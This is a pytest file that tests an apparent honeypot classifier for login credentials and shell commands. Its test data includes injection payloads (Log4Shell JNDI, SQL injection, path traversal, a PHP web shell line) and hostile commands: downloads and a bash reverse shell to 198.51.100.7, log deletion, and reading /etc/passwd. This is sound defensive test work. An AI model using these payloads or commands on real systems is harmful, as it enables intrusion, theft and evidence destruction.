import time

import pytest

from app.utils import Classification, classify_attempt, classify_command


def slow_attempt(username, password):
    """Classify an attempt made long after connecting by a client that tried one username."""
    return classify_attempt(username, password, time.time() - 60, unique_user_count=1)


@pytest.mark.parametrize("password", [
    "123456",
    "hunter2",
    "P@ssw0rd!",
    "correct horse battery staple",
])
def test_ordinary_password_is_a_password_guess(password):
    assert slow_attempt("admin", password) == Classification.PASSWORD_GUESS


@pytest.mark.parametrize("username, password", [
    ("${jndi:ldap://198.51.100.7/a}", "x"),
    ("admin", "' OR 1=1"),
    ("admin", "1 UNION SELECT name FROM users"),
    ("admin", "x'; DROP TABLE users"),
    ("admin", "../../etc/passwd"),
    ("admin", "<?php system($_GET['c']); ?>"),
    ("admin", r"\x90\x90\x90\x90"),
])
def test_injection_in_credentials_is_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.EXPLOIT_ATTEMPT


@pytest.mark.parametrize("command, expected", [
    ("wget http://198.51.100.7/a.sh", Classification.MALWARE_DOWNLOAD),
    ("curl -O https://198.51.100.7/a", Classification.MALWARE_DOWNLOAD),
    ("tftp 198.51.100.7", Classification.MALWARE_DOWNLOAD),
    ("uname -a", Classification.RECONNAISSANCE),
    ("WHOAMI", Classification.RECONNAISSANCE),
    ("cat /etc/passwd", Classification.RECONNAISSANCE),
    ("cat /proc/cpuinfo", Classification.RECONNAISSANCE),
    ("chmod +x payload.sh", Classification.CRITICAL_ACTIVITY),
    ("chmod 777 payload", Classification.CRITICAL_ACTIVITY),
    ("rm -f /var/log/auth.log", Classification.CRITICAL_ACTIVITY),
    ("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", Classification.CRITICAL_ACTIVITY),
    ("python -c 'import socket'", Classification.CRITICAL_ACTIVITY),
    ("nohup ./miner &", Classification.CRITICAL_ACTIVITY),
    ("ls -la", Classification.COMMAND_EXEC),
    ("cd /tmp", Classification.COMMAND_EXEC),
    ("", Classification.COMMAND_EXEC),
])
def test_command_classification(command, expected):
    assert classify_command(command) == expected


@pytest.mark.parametrize("username, password", [
    ("admin", "admin;123"),
    ("admin", "pa--word"),
    ("admin", "Reunion2024"),
    ("selection", "x"),
    ("union", "select"),
    ("admin", "a;b;c"),
    ("admin", "--secret--"),
    ("admin", "don't--stop"),
    ("admin", "p@ss'#1"),
    ("admin", "drop table"),
    ("admin", "rock'n'roll or bust"),
    ("admin", "color or 1=2"),
    ("o'brien", "x"),
])
def test_ordinary_credentials_are_not_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.PASSWORD_GUESS


@pytest.mark.parametrize("username, password", [
    ("admin", "' or '1'='1"),
    ("admin", '" or ""="'),
    ("admin", "') OR ('a'='a"),
    ("admin", "x or 1=1"),
    ("admin'--", "x"),
    ("admin' #", "x"),
    ("admin", "') -- "),
    ("admin", "1 union all select password from users"),
    ("admin", "1/**/UNION/**/SELECT/**/1"),
    ("admin", "1'+union+select+1"),
    ("admin", "1; DROP TABLE users"),
    ("admin", "x'; insert into users values ('a')"),
    ("admin", "' AND SLEEP(5)-- "),
    ("admin", "1'; WAITFOR DELAY '0:0:5'"),
])
def test_sql_injection_in_credentials_is_an_exploit_attempt(username, password):
    assert slow_attempt(username, password) == Classification.EXPLOIT_ATTEMPT
